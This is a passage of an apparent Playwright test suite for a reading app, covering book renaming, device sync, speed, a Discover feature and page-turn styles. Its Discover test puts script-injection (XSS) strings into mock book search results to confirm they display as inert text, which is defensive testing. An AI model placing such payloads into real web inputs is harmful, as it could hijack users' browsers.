  // Sync colour names and Up next to B
  await sync(a); await sync(b);
  check('Up next and colour names sync to B', !(await b.locator('#upnext').isHidden()) && await b.evaluate(() => __ns.S.marks.get('cfg-colors')?.map?.y === 'Key idea'));
},
async names() {
  const N = await import('../assets/www/namer.js').catch(() => null); if (N) check('an author line is a name, not half a sentence', N.nameLike('Benjamin Graham') && N.nameLike('J. K. Rowling') && N.nameLike('Ludwig van Beethoven and A. B. Smith') && N.nameLike('BENJAMIN GRAHAM') && !N.nameLike('first-time analysts. When receivables grow faster') && !N.nameLike('Working capital is the money a business ties up')); if (N) check('no made-up author', N.formatLabel('Reading the Statements', '(anonymous)') === 'Reading the Statements' && N.formatLabel('Meditations', 'Marcus Aurelius') === 'Meditations - Marcus Aurelius'); // Correct book names: messy names, wrong ISBN, offline, junk PDF info, article/paper skipped, collision, refused rename, changed URI, Drive rename sync, Keep
  const a = await device('A'), b = await device('B');
  // Stand-in Open Library responses on /_web
  PAGES.set('https://openlibrary.org/search.json?isbn=9780141439518&fields=title,author_name,edition_count,cover_i&limit=6', { url: 'https://openlibrary.org/search.json', type: 'application/json', body: Buffer.from(JSON.stringify({ docs: [{ title: 'Pride and Prejudice', author_name: ['Jane Austen'] }] })) });
  PAGES.set('https://openlibrary.org/search.json?isbn=9780451524935&fields=title,author_name,edition_count,cover_i&limit=6', { url: 'https://openlibrary.org/search.json', type: 'application/json', body: Buffer.from(JSON.stringify({ docs: [{ title: 'Nineteen Eighty-Four', author_name: ['George Orwell'] }] })) });
  // 1. Unit checks via namer.js inside the browser
  const unit = await a.evaluate(async () => {
    const N = await import('./namer.js');
    return {
      messy1: N.isMessy('scan0012.pdf'),
      messy2: N.isMessy('9780141439518_libgen.epub'),
      clean: !N.isMessy('Pride and Prejudice - Jane Austen.epub'),
      junk1: N.cleanMeta('Microsoft Word - final.docx') === '',
      junk2: N.cleanMeta('untitled') === '',
      isbn13: N.validIsbn13('978-0-14-143951-8') === '9780141439518',
      isbnBad: N.validIsbn13('978-0-14-143951-9') === '',
      notArt: !N.isBook({ title: 'Blog', web: 'https://x.com/a' }, 'Some text'),
      notPaper: !N.isBook({ title: 'Paper', shelf: 'Research papers' }, 'Abstract: we propose'),
      notBill: !N.isBook({ title: 'Electricity bill march' }, 'Amount due'),
    };
  });
  check('namer rules: messy, junk PDF info, ISBN check digit, article/paper/bill skipped', Object.values(unit).every(Boolean), JSON.stringify(unit));
  // 2. Messy book with matching ISBN -> Open Library matches; wrong advertised ISBN -> rejected
  put({ id: 'messy1', name: 'scan0012.txt', mimeType: 'text/plain', body: Buffer.from('# Pride and Prejudice\n\nBy Jane Austen. ISBN 978-0-14-143951-8.\n\nIt is a truth universally acknowledged.') });
  put({ id: 'wrongisbn', name: 'scan0099.txt', mimeType: 'text/plain', body: Buffer.from('# The Quiet Garden\n\nA story of flowers and rain. Also by this publisher: ISBN 978-0-451-52493-5.') });
  await open(a, 'scan0012.txt'); await shown(a);
  const s1 = await a.evaluate(() => __ns.suggestName(__ns.R.id));
  check('messy book finds Title - Author via Open Library', s1?.label === 'Pride and Prejudice - Jane Austen' && s1?.sure, JSON.stringify(s1));
  await back(a);
  await open(a, 'scan0099.txt'); await shown(a);
  const s2 = await a.evaluate(() => __ns.suggestName(__ns.R.id));
  check('wrong advertised ISBN in file is rejected', !s2 || !s2.label.includes('Nineteen'), JSON.stringify(s2));
  await back(a);
  // 3. Drive rename + collision (" (2)") + synced to B as the SAME book
  put({ id: 'collide', name: 'Pride and Prejudice - Jane Austen.txt', mimeType: 'text/plain', body: Buffer.from('Existing file') });
  const mid = await a.evaluate(() => [...__ns.S.books].find(([, x]) => x.drive.title === 'scan0012.txt')[0]);
  await a.evaluate((id) => __ns.renameBook(id, 'Pride and Prejudice - Jane Austen'), mid);
  check('Drive rename avoids collision with (2)', D.get('messy1').name === 'Pride and Prejudice - Jane Austen (2).txt', D.get('messy1').name);
  await sync(a); await sync(b);
  check('Drive rename seen on B as the same book (no duplicate)', await b.evaluate(() => [...__ns.S.books.values()].filter((x) => x.drive.uri === 'drive:messy1').length === 1 && [...__ns.S.books.values()].find((x) => x.drive.uri === 'drive:messy1').title === 'Pride and Prejudice - Jane Austen'));
  // 4. Changed URI on device rename keeps notes, place, and Up next queue
  const movedOk = await a.evaluate(async () => {
    const S = __ns.S, id = 'n-uri1';
    await S.putFile(id, new Blob(['# Book\n\nText'], { type: 'text/plain' }));
    await S.save0('books', id, { title: 'scan1', pages: 1, size: 12, added: 1, pos: { p: 1, o: 5 }, pct: 0.5, drive: { uri: 'content://doc/old', title: 'scan1.txt', place: 'this device', sha: 'a', mod: 1, saved: 1 } }, true);
    await S.save0('marks', 'm-uri1', { t: 'hl', book: id, p: 1, o: 0, p2: 1, o2: 4, c: 'y', q: 'Book', n: 'keepme', at: 1 }, true);
    await __ns.setQueue([id]);
    const orig = window.Native.rename;
    window.Native.rename = (cb, u, nm) => window.__cb(cb, { uri: 'content://doc/new', name: nm, mod: 2, write: true, place: 'this device' });
    const newId = await __ns.renameBook(id, 'Real Book');
    window.Native.rename = orig;
    return newId !== id && !S.books.has(id) && S.books.get(newId)?.title === 'Real Book' && S.books.get(newId)?.pos?.o === 5 && S.marksOf(newId).some((m) => m.n === 'keepme') && (S.marks.get('cfg-queue')?.list || []).includes(newId);
  });
  check('changed URI on device rename keeps notes, place and Up next', movedOk);
  // 5. Rename refused changes title in app without failing
  const refOk = await a.evaluate(async () => {
    const S = __ns.S, id = 'n-ref1';
    await S.save0('books', id, { title: 'scan2', pages: 1, size: 12, added: 1, drive: { uri: 'content://doc/ro', title: 'scan2.txt', place: 'this device', sha: 'b', mod: 1, saved: 1 } }, true);
    const orig = window.Native.rename;
    window.Native.rename = (cb) => window.__cb(cb, { err: 'norename' });
    await __ns.renameBook(id, 'App Title Only');
    window.Native.rename = orig;
    return S.books.get(id)?.title === 'App Title Only' && document.querySelector('#toast').textContent.includes('only its title in Nightstand');
  });
  check('rename refused updates app title and explains plainly', refOk);
  // 6. Offline fallback & online lookup switch off
  down = true;
  const offOk = await a.evaluate(async () => {
    const N = await import('./namer.js');
    N.lookupOn(false);
    const off = !N.lookupOn();
    N.lookupOn(true);
    return off;
  });
  down = false;
  check('online lookup switch toggles off cleanly', offOk);
},
async speed() { // generous limits to catch big regressions without flaking on a slow CI runner
  const a = await device('S');
  await a.evaluate(async () => {
    const db = await new Promise((ok) => { const r = indexedDB.open('nightstand', 1); r.onsuccess = () => ok(r.result); });
    const tx = db.transaction('docs', 'readwrite'), ds = tx.objectStore('docs'), now = Date.now(), shelves = ['Finance', 'History', 'Science', 'Fiction', 'Maths'];
    for (let i = 0; i < 300; i++) {
      const id = 'sp' + i;
      ds.put({ d: { title: `Speed Book ${i}`, pages: 200, size: 1e6, added: now - i * 1000, opened: i < 5 ? now - i * 500 : 0, pct: i < 2 ? 0.3 : 0, pos: { p: 1, o: 0 }, shelf: shelves[i % 5], auto: 1, drive: { uri: 'drive:' + id, title: `S${i}.pdf`, place: 'Google Drive', sha: 'x' + i, mod: now, saved: now } } }, 'books/' + id);
      for (let m = 0; m < 3; m++) ds.put({ d: { t: 'hl', book: id, p: m + 1, o: 0, p2: m + 1, o2: 12, c: 'y', q: 'Quote ' + m, n: 'Note ' + i, at: now - i * 100, updated: now } }, `marks/sm-${id}-${m}`);
    }
    await new Promise((ok, no) => { tx.oncomplete = ok; tx.onerror = no; });
    db.close();
  });
  let t0 = performance.now();
  await a.reload({ waitUntil: 'domcontentloaded' });
  await a.waitForFunction(() => document.querySelectorAll('#grid .bk').length >= 1 && window.__ns?.S.booted);
  const bootMs = performance.now() - t0;
  const initTiles = await a.locator('#grid .bk').count();
  check('300-book library boots fast and windows tiles', bootMs < 4000 && initTiles <= 60, `boot=${Math.round(bootMs)}ms tiles=${initTiles}`);
  t0 = performance.now(); await a.fill('#find', 'Speed Book 299'); await a.waitForFunction(() => document.querySelectorAll('#grid .bk').length === 1);
  check('library search over 300 books finds off-window book fast', performance.now() - t0 < 1500);
  await a.fill('#find', '');
  t0 = performance.now(); await a.click('#libStats'); await a.waitForSelector('#sheet .st-line'); const stMs = performance.now() - t0; await a.evaluate(() => __back());
  t0 = performance.now(); await a.click('#libNotes'); await a.waitForSelector('#sheet .it'); const ntMs = performance.now() - t0; await a.evaluate(() => __back());
  check('stats and notes sheets open fast on 300 books / 900 marks', stMs < 2000 && ntMs < 2000, `stats=${Math.round(stMs)}ms notes=${Math.round(ntMs)}ms`);
  // Open book, turn page, search, and relaunch straight into last book via snapshot
  await open(a, 'Finance'); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a);
  t0 = performance.now(); await a.evaluate(() => __ns.turn(1)); await a.waitForFunction(() => document.querySelector('#wait').hidden);
  check('page turn is fast', performance.now() - t0 < 1000);
  // the quick search must find what the full one finds, also over the end of a line
  const seek = await a.evaluate(async () => { const x = __ns.R.x, tight = (s) => s.toLowerCase().replace(/[\s\-\u00ad\u2010\u2011]+/g, ''); let bad = []; for (let p = 1; p <= Math.min(6, __ns.R.N); p++) { const full = (await x.raw(p)).text; x.rawC.delete(p); const fast = tight(await x.textOf(p)); for (const w of full.split(/\s+/)) if (!fast.includes(tight(w))) bad.push(w); } return bad; }); check('the quick search misses no word', !seek.length, seek.slice(0, 8).join());
  await a.evaluate(() => { localStorage.setItem('ns-open', '1'); });
  t0 = performance.now(); await a.reload({ waitUntil: 'domcontentloaded' });
  await a.waitForFunction(() => !document.querySelector('#rd').hidden && document.querySelector('#wait').hidden && document.querySelector('#flow').textContent.includes('Working capital'));
  const reopenMs = performance.now() - t0;
  check('relaunch straight back into last open book is fast', reopenMs < 3000, `reopen=${Math.round(reopenMs)}ms`);
  // tapping and turning while the saved page is shown and the book still loads must do no harm
  await a.waitForFunction(() => __ns.R.sec); await a.waitForTimeout(900); const hasty = await a.evaluate(async () => { const id = __ns.R.id, was = { ...__ns.R.pos }; __back(); while (__ns.R.id) __back(); await new Promise((r) => setTimeout(r, 300)); const p = __ns.openBook(id); let bad = ''; for (let i = 0; i < 3; i++) { try { await __ns.turn(1); } catch (e) { bad = String(e); } await new Promise((r) => setTimeout(r, 15)); } await p; await new Promise((r) => setTimeout(r, 600)); return { bad, id: __ns.R.id === id, sec: !!__ns.R.sec, p: __ns.R.pos.p, was: was.p, text: document.querySelector('#flow').textContent.length > 100 }; }); check('turning before the book is ready does no harm', !hasty.bad && hasty.id && hasty.sec && hasty.text && hasty.p >= hasty.was && hasty.p <= hasty.was + 2, JSON.stringify(hasty));
},
async discover() { // Discover: search, papers, synced Read later, For you, ratings, offline, hostile text, lookup switch off, sizes, zero startup cost
  const png = readFileSync(root + '/icon-192.png');
  // Stand-in responses on /_web
  PAGES.set('re:^https://covers\\.openlibrary\\.org/', { type: 'image/png', body: png });
  PAGES.set('re:^https://openlibrary\\.org/search\\.json\\?.*Intelligent', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ docs: [
      { key: '/works/OL1W', title: 'The Intelligent Investor', author_name: ['Benjamin Graham'], first_publish_year: 1949, cover_i: 36434, ratings_average: 4.32, ratings_count: 1840, number_of_pages_median: 640, subject: ['Finance', 'Value investing'], first_sentence: ['The classic text on value investing and margin of safety.'], ia: ['intelligentinv00grah'], public_scan_b: true },
      { key: '/works/OL2W', title: 'Hostile <img src=x onerror=window.xss=1>', author_name: ['<script>window.xss=1</script>Evil Author'], first_publish_year: 1920, cover_i: 99, subject: ['<b>Finance</b>'] },
    ] })),
  });
  PAGES.set('https://openlibrary.org/works/OL1W.json', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ description: { value: 'Benjamin Graham teaches defensive and enterprising value investing with a margin of safety.' }, subjects: ['Finance', 'Value investing', 'Stocks'] })),
  });
  PAGES.set('https://openlibrary.org/works/OL2W.json', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ description: '<script>window.xss=1</script>Safe plain text description' })),
  });
  PAGES.set('re:^https://www\\.googleapis\\.com/books/v1/volumes', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ items: [{ volumeInfo: { title: 'Security Analysis', averageRating: 4.5, ratingsCount: 210, description: 'Google Books fallback description.' } }] })),
  });
  PAGES.set('re:^https://openlibrary\\.org/search\\.json', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ docs: [
      { key: '/works/OL10W', title: 'Security Analysis', author_name: ['Benjamin Graham'], first_publish_year: 1934, ratings_average: 4.5, ratings_count: 210, subject: ['Finance'] },
      { key: '/works/OL11W', title: 'Margin of Safety', author_name: ['Seth Klarman'], first_publish_year: 1991, ratings_average: 4.6, ratings_count: 320, subject: ['Finance', 'Investing'] },
      { key: '/works/OL12W', title: 'Common Stocks and Uncommon Profits', author_name: ['Philip Fisher'], first_publish_year: 1958, ratings_average: 4.4, ratings_count: 410, subject: ['Finance'] },
      { key: '/works/OL13W', title: 'Graham Extra Book', author_name: ['Benjamin Graham'], first_publish_year: 1937, subject: ['Finance'] },
      { key: '/works/OL14W', title: 'Graham Third Book', author_name: ['Benjamin Graham'], first_publish_year: 1940, subject: ['Finance'] },
      { key: '/works/OL15W', title: 'Meditations', author_name: ['Marcus Aurelius'], first_publish_year: 180, ratings_average: 4.7, ratings_count: 5000, subject: ['Philosophy', 'Stoicism'], public_scan_b: true, ia: ['meditations00marc'] },
    ] })),
  });
  PAGES.set('re:^https://export\\.arxiv\\.org/api/query', {
    type: 'application/atom+xml',
    body: Buffer.from(`<?xml version="1.0" encoding="UTF-8"?><feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/1706.03762</id><title>Attention Is All You Need</title><summary>We propose a new simple network architecture, the Transformer.</summary><published>2017-06-12T00:00:00Z</published><author><name>Ashish Vaswani</name></author><link title="pdf" href="https://arxiv.org/pdf/1706.03762.pdf" type="application/pdf"/></entry></feed>`),
  });
  PAGES.set('re:^https://api\\.openalex\\.org/works', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ results: [{
      id: 'https://openalex.org/W1', title: 'Attention Is All You Need', publication_year: 2017, cited_by_count: 140000,
      authorships: [{ author: { display_name: 'Ashish Vaswani' } }],
      open_access: { is_oa: true, oa_url: 'https://arxiv.org/pdf/1706.03762.pdf' },
      primary_location: { pdf_url: 'https://arxiv.org/pdf/1706.03762.pdf' },
      abstract_inverted_index: { We: [0], propose: [1], Transformer: [2] },
    }] })),
  });
  PAGES.set('https://arxiv.org/pdf/1706.03762.pdf', { url: 'https://arxiv.org/pdf/1706.03762.pdf', type: 'application/pdf', body: T('one.pdf') });

  // 1. Launch time unchanged: zero /_web calls and discover.js not loaded at start
  webLog.length = 0;
  const a = await device('A'), b = await device('B');
  const startScripts = await a.evaluate(() => performance.getEntriesByType('resource').map((x) => x.name));
  check('no discover.js or online lookup calls at launch', webLog.length === 0 && !startScripts.some((x) => x.includes('discover.js')), JSON.stringify(webLog));

  // Seed a Finance book on A so "For you" has reading history
  await a.evaluate(async () => {
    await __ns.S.save0('books', 'b-fin', { title: 'Security Analysis - Benjamin Graham', shelf: 'Finance', pages: 400, size: 1000, added: Date.now() - 864e5, opened: Date.now(), pct: 0.6, pos: { p: 10, o: 0 }, drive: { uri: 'drive:b-fin', title: 'Security Analysis.pdf', place: 'Google Drive', sha: 'x', saved: Date.now() } }, true);
    __ns.Cloud.noteRead('b-fin', (e) => { e.m = 45; });
  });

  // 2. Open Discover -> For you recommendations with reasons, exclusions (owned book excluded, max 2/author)
  await a.click('#libDiscover');
  await a.waitForSelector('#sheet .d-card');
  const fyText = await a.locator('#sheet').innerText(), fyTitles = await a.locator('#sheet .d-title').allInnerTexts();
  check('For you shows recommendations with reason and excludes owned book', /Because you read/.test(fyText) && !fyTitles.includes('Security Analysis') && fyTitles.includes('Margin of Safety'), JSON.stringify(fyTitles));
  const grahamCount = await a.locator('#sheet .d-card', { hasText: 'Benjamin Graham' }).count();
  check('For you limits to at most 2 per author', grahamCount <= 2, `graham=${grahamCount}`);
  // Recommendations that arrive late never wipe what is being typed on another tab
  await a.locator('#sheet button', { hasText: 'Refresh' }).click(); await a.locator('#sheet .seg button', { hasText: /^Books$/ }).click(); await a.locator('#sheet input[type=search]').fill('Intelligent Inv');
  await a.waitForTimeout(1500); const typed = await a.locator('#sheet input[type=search]').inputValue(); check('typing in Discover survives late recommendations', typed === 'Intelligent Inv', typed);
  await a.locator('#sheet .seg button', { hasText: 'For you' }).click(); await a.waitForSelector('#sheet .d-card'); await a.waitForTimeout(300);
  // Dismiss ("Not for me") removes item and syncs to B
  await a.locator('#sheet .d-card', { hasText: 'Margin of Safety' }).locator('button', { hasText: 'Not for me' }).click();
  await a.waitForTimeout(150);
  check('Not for me hides dismissed recommendation', !(await a.locator('#sheet').innerText()).includes('Margin of Safety'));

  // 3. Search books online (Open Library + hostile text + details + Goodreads button + legal free copy)
  await btn(a, 'Books').click();
  await a.fill('[aria-label="Search books online"]', 'Intelligent Investor');
  await btn(a, 'Search').click();
  await a.waitForSelector('#sheet .d-card');
  const srText = await a.locator('#sheet').innerText();
  check('book search shows rating with Open Library source (never Goodreads)', srText.includes('4.3') && srText.includes('Open Library') && !srText.includes('4.3 · Goodreads'), srText.slice(0, 400));
  check('hostile text in results is rendered as text and never executes', !await a.evaluate(() => !!window.xss) && srText.includes('<img src=x onerror=window.xss=1>'));
  // Tap details
  await a.locator('#sheet .d-open', { hasText: 'The Intelligent Investor' }).click();
  await a.waitForSelector('#sheet button:has-text("See on Goodreads")');
  const detText = await a.locator('#sheet').innerText();
  check('book details shows full description, legal free copy, and Goodreads link', detText.includes('margin of safety') && detText.includes('Read free on Internet Archive') && detText.includes('See on Goodreads'), detText.slice(0, 500));

  // 4. Read later synced between A & B, library line, deletion tombstone, older-version safety, auto-remove on import
  await a.locator('#sheet .d-st button', { hasText: 'Want to read' }).click();
  await a.waitForTimeout(150);
  await a.evaluate(() => __back());
  check('Back in the details returns to the found books', await a.locator('#sheet .d-open', { hasText: 'The Intelligent Investor' }).count() > 0);
  await a.evaluate(() => __back());
  check('library shows Read later line when non-empty', !(await a.locator('#wishline').isHidden()) && (await a.locator('#wishline').innerText()).includes('The Intelligent Investor'));
  await sync(a); await sync(b);
  check('Read later syncs to second device', !(await b.locator('#wishline').isHidden()) && (await b.locator('#wishline').innerText()).includes('The Intelligent Investor'));
  // Simulate an older app version writing library.json without `wish`: newer device must NOT lose its wish list!
  const oldLib = lib(); delete oldLib.wish;
  const lf = [...D.values()].find((f) => f.name === 'library.json'); lf.body = Buffer.from(JSON.stringify(oldLib)); lf.mod = clock += 1000;
  await sync(a);
  check('older app version writing library.json does not lose Read later', Object.keys(lib().wish || {}).length === 1 && !(await a.locator('#wishline').isHidden()));
  // Delete on B -> tombstone removes on A
  await b.click('#wishline'); await b.waitForSelector('#sheet .d-card');
  await b.locator('#sheet .d-st button.on').click(); await b.waitForTimeout(150); await b.evaluate(() => __back());
  await sync(b); await sync(a);
  check('Read later deletion syncs via tombstone', await a.locator('#wishline').isHidden() && Object.keys(lib().gone || {}).some((k) => k.startsWith('wish/')));
  // Auto-remove from Read later when a matching book is imported
  await a.evaluate(async () => { await __ns.Cloud.saveWish('w-lamp', { kind: 'book', title: 'The Lamp Keeper', author: '' }); });
  await open(a, 'Lamp.epub'); await shown(a); await back(a); await a.waitForTimeout(250);
  check('importing a matching book auto-removes it from Read later', await a.evaluate(() => !__ns.Cloud.wish()['w-lamp']));

  // 5. Research papers (arXiv + OpenAlex merged citations + Open the PDF here)
  await a.click('#libDiscover'); await btn(a, 'Papers').click();
  await a.fill('[aria-label="Search research papers"]', 'attention');
  await btn(a, 'Search').click();
  await a.waitForSelector('#sheet .d-card');
  const pText = await a.locator('#sheet').innerText();
  check('papers tab merges arXiv + OpenAlex with citations', pText.includes('Attention Is All You Need') && pText.includes('140,000 citations'), pText.slice(0, 400));
  await a.locator('#sheet .d-open', { hasText: 'Attention Is All You Need' }).click();
  await btn(a, 'Open the PDF here').click();
  await shown(a);
  check('Open the PDF here imports and opens the paper PDF', (await a.locator('#flow').innerText()).includes('Working capital'));
  await back(a);

  // 6. Own-book rating lookup (Open Library only, no Google Books, shown under cover & in book sheet)
  await a.evaluate(() => __ns.bookSheet('b-fin'));
  await a.waitForFunction(() => document.querySelector('#sheet').innerText.includes('4.5'));
  const bsText = await a.locator('#sheet').innerText();
  check('own book sheet shows rating with Open Library label and See on Goodreads', bsText.includes('4.5') && bsText.includes('Open Library') && !bsText.includes('Google Books') && bsText.includes('See on Goodreads'), bsText.slice(0, 400));
  await a.evaluate(() => __back());
  check('rating shown small under cover in library', (await a.locator('#grid').innerText()).includes('★ 4.5'));

  // 7. Lookup switch OFF = zero network calls; offline shows cached lists
  await a.evaluate(() => localStorage.setItem('ns-lookup', 'no'));
  const nBefore = webLog.length;
  await a.click('#libDiscover');
  await btn(a, 'Books').click();
  await a.fill('[aria-label="Search books online"]', 'Stoicism');
  await btn(a, 'Search').click();
  await a.waitForTimeout(200);
  check('online lookup switch off sends nothing and explains plainly', webLog.length === nBefore && (await a.locator('#sheet').innerText()).includes('Online lookups are turned off'));
  await a.evaluate(() => { __back(); localStorage.setItem('ns-lookup', 'yes'); });
  // Offline mode shows cached recommendations
  await a.evaluate(() => Object.defineProperty(navigator, 'onLine', { get: () => false, configurable: true }));
  await a.click('#libDiscover');
  await a.waitForTimeout(200);
  const offText = await a.locator('#sheet').innerText();
  check('offline Discover shows cached lists and plain offline message', offText.includes('Offline') && offText.includes('showing your saved lists'), offText.slice(0, 300));
  await a.evaluate(() => { __back(); Object.defineProperty(navigator, 'onLine', { get: () => true, configurable: true }); });

  // 8. Background sync UI & __bgSync checksum-only check
  await a.evaluate(() => {
    let on = false;
    window.Native.bgState = () => JSON.stringify({ on, running: on, notif: false, battery: false, samsung: true, ticks: 0 });
    window.Native.bgSet = (v) => { on = !!v; window.__bgState(); };
    window.Native.bgAck = () => { window.__acked = (window.__acked || 0) + 1; };
    __ns.driveSheet();
  });
  await btn(a, 'Keep running in the background: off').click();
  await a.waitForTimeout(250);
  const bgUi = await a.locator('#sheet').innerText();
  check('Drive sheet shows background switch, refusal states, and Samsung hint', bgUi.includes('Keep running in the background: on') && bgUi.includes('Never sleeping apps') && bgUi.includes('Notification permission was refused') && bgUi.includes('Open app settings'), bgUi.slice(0, 500));
  await a.evaluate(() => __back());
  await sync(a);
  const w0 = log.filter((l) => /^(PATCH|PUT|POST)/.test(l)).length;
  await a.evaluate(() => window.__bgSync());
  await a.waitForTimeout(300);
  check('__bgSync acknowledges tick and writes nothing when checksum matches', await a.evaluate(() => window.__acked === 1) && log.filter((l) => /^(PATCH|PUT|POST)/.test(l)).length === w0);

  // 9. Discover layout at all four exact sizes (no horizontal overflow, buttons >= 44px)
  const cases = [
    ['tab-land', { width: 1005, height: 600 }, 1.33],
    ['tab-port', { width: 600, height: 1005 }, 1.33],
    ['poco-port', { width: 393, height: 873 }, 2.75],
    ['poco-land', { width: 873, height: 393 }, 2.75],
  ];
  for (const [tag, vp, dpr] of cases) {
    const c = await br.newContext({ viewport: vp, deviceScaleFactor: dpr, hasTouch: true, serviceWorkers: 'block' });
    await c.addInitScript(() => { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); localStorage.setItem('ns-client', 'a.apps.googleusercontent.com'); localStorage.setItem('ns-tip', '1'); });
    await c.route(/googleapis\.com/, async (r) => { const q = r.request(); if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' } }); r.fulfill(drive(q.method(), q.url(), q.postDataBuffer(), q.headers())); });
    const p = await c.newPage(); p.on('pageerror', (e) => errs.push('disc-' + tag + ': ' + e.message));
    await p.goto(HOME); await p.waitForFunction(() => window.__ns?.S.booted);
    await p.click('#libDiscover'); await p.waitForSelector('#sheet .d-card');
    const over = await p.evaluate(() => document.querySelector('#sheet').scrollWidth > document.querySelector('#sheet').clientWidth + 1);
    const small = await p.evaluate(() => [...document.querySelectorAll('#sheet button')].filter((x) => x.offsetParent).some((x) => { const r = x.getBoundingClientRect(); return r.width > 0 && r.height > 0 && (r.width < 43 || r.height < 43); }));
    await shot(p, `discover-${tag}`);
    check(`discover ${tag}: no overflow and tap targets >= 44px`, !over && !small, `over=${over} small=${small}`);
    await c.close();
  }
},
look: async () => {
  // 1. Page turn styles (paper, slide, none) forwards, backwards, 20 fast turns, cancelled drag, text selection, reduced motion
  const a = await device('look-phone', { width: 393, height: 873 });
  await a.evaluate(async () => {
    const { S, openBook } = window.__ns;
    // Create a multi-page plain text book with rich content (finance terms, dates, names)
    const para = (i) => `Chapter ${Math.ceil(i / 4)}. In 2024, Warren Buffett explained that EBITDA and CAGR are crucial metrics for evaluating extraordinary businesses. However, therefore investors must understand the intrinsic principle of compounding over 20% annually. Paragraph ${i} demonstrates how liquidity and solvency differ fundamentally in modern accounting.\n\n`;
    const body = Array.from({ length: 40 }, (_, i) => para(i + 1)).join('');
    const id = 'look-book-1';
    await S.putFile(id, new Blob([body], { type: 'text/plain' }));
    S.save('books', id, { title: 'The Intelligent Investor', author: 'Benjamin Graham', shelf: 'Finance', size: body.length, pages: 1, added: Date.now(), drive: { off: 'text' } });
    await openBook(id);
  });
  await a.waitForFunction(() => window.__ns.R.pages > 3);

  for (const st of ['paper', 'slide', 'none']) {
    await a.evaluate((s) => {
      const p = JSON.parse(localStorage.getItem('ns-display') || '{}');
      p.turn = s; localStorage.setItem('ns-display', JSON.stringify(p));
    }, st);
    // Reload display pref via aaSheet chip
    await a.evaluate(() => { document.querySelector('#rd').classList.remove('clean'); });
    await a.click('#top button[aria-label="Display settings"]');
    await a.click(`#sheet button.chip:has-text("${st[0].toUpperCase() + st.slice(1)}")`);
    await a.evaluate(() => __back());

    const p0 = await a.evaluate(() => window.__ns.R.page);
    await a.evaluate(() => window.__ns.turn(1));
    await a.waitForFunction(() => !document.querySelector('.turn-layer'));
    const p1 = await a.evaluate(() => window.__ns.R.page);
    await a.evaluate(() => window.__ns.turn(-1));
    await a.waitForFunction(() => !document.querySelector('.turn-layer'));
    const p2 = await a.evaluate(() => window.__ns.R.page);
    const leftLayers = await a.evaluate(() => document.querySelectorAll('.turn-layer').length);
    check(`turn style ${st}: forward, backward, no leftover layers`, p1 === p0 + 1 && p2 === p0 && leftLayers === 0, `p0=${p0} p1=${p1} p2=${p2} layers=${leftLayers}`);
  }

  // 20 fast repeated turns must not queue up and must land on the exact page
  await a.evaluate(async () => {
    for (let i = 0; i < 10; i++) window.__ns.turn(1);
    for (let i = 0; i < 10; i++) window.__ns.turn(-1);
  });
  await a.waitForFunction(() => !document.querySelector('.turn-layer'));
  const afterFast = await a.evaluate(() => ({ page: window.__ns.R.page, layers: document.querySelectorAll('.turn-layer').length }));
  check('20 fast turns land on start page with 0 leftover layers', afterFast.page === 0 && afterFast.layers === 0, JSON.stringify(afterFast));

  // Mid-turn screenshot (light paper + night paper)
  await a.evaluate(async () => {
    const tm = await import('./turn.js');
    const book = document.querySelector('#book'), flow = document.querySelector('#flow'), view = document.querySelector('#view');
    const front = tm.snapBook(book, flow, 0, book.clientWidth, null); book.scrollLeft = book.clientWidth;
    const ctrl = tm.startTurn({ view, style: 'paper', dir: 1, front, grabY: 0.85 });
    ctrl.set(0.45);
  });
  await shot(a, 'look-midturn-phone-paper');
  await a.evaluate(async () => {
    const tm = await import('./turn.js');
    tm.finishNow();
    document.documentElement.dataset.paper = 'night';
    const book = document.querySelector('#book'), flow = document.querySelector('#flow'), view = document.querySelector('#view');
    const front = tm.snapBook(book, flow, 0, book.clientWidth, null); book.scrollLeft = book.clientWidth;
    const ctrl = tm.startTurn({ view, style: 'paper', dir: 1, front, grabY: 0.82 });
    ctrl.set(0.48);
  });
  await shot(a, 'look-midturn-phone-night');
  await a.evaluate(async () => { (await import('./turn.js')).finishNow(); document.querySelector('#book').scrollLeft = 0; document.documentElement.dataset.paper = 'paper'; });
  // the sheet that turns must look exactly like the page it was made from
  for (const n of [1, 2, 3]) {
    await a.evaluate((k) => { while (__ns.R.page < k) { __ns.turn(1); __turnDone(); } }, n); await a.waitForTimeout(700);
    const clip = { x: 0, y: 40, width: 393, height: 780 }, live = await a.screenshot({ clip });
    await a.evaluate(async () => { const tm = await import('./turn.js'), b = document.querySelector('#book'); const s = window.__sn = tm.snapBook(b, document.querySelector('#flow'), __ns.R.page, b.clientWidth, null); s.classList.add('on'); document.querySelector('#view').append(s); b.style.opacity = 0; });
    const copy = await a.screenshot({ clip }); await a.evaluate(() => { __sn.remove(); document.querySelector('#book').style.opacity = ''; });
    check(`the turning sheet shows page ${n + 1} exactly`, live.equals(copy));
  }
  await a.evaluate(() => { while (__ns.R.page > 0) { __ns.turn(-1); __turnDone(); } }); await a.waitForTimeout(100);

  // Cancelled drag stays on same page
  const beforeDrag = await a.evaluate(() => window.__ns.R.page);
  await a.evaluate(() => {
    const b = document.querySelector('#book');
    b.dispatchEvent(new PointerEvent('pointerdown', { pointerId: 1, isPrimary: true, clientX: 340, clientY: 500, pointerType: 'touch' }));
    b.dispatchEvent(new PointerEvent('pointermove', { pointerId: 1, isPrimary: true, clientX: 300, clientY: 500, pointerType: 'touch' }));
    b.dispatchEvent(new PointerEvent('pointerup', { pointerId: 1, isPrimary: true, clientX: 300, clientY: 500, pointerType: 'touch' }));
  });
  await a.waitForTimeout(300);
  check('cancelled drag stays on same page', await a.evaluate(() => window.__ns.R.page) === beforeDrag);

  // a turn that is being put back stays back when something else interrupts it, and a new swipe starts from the right page
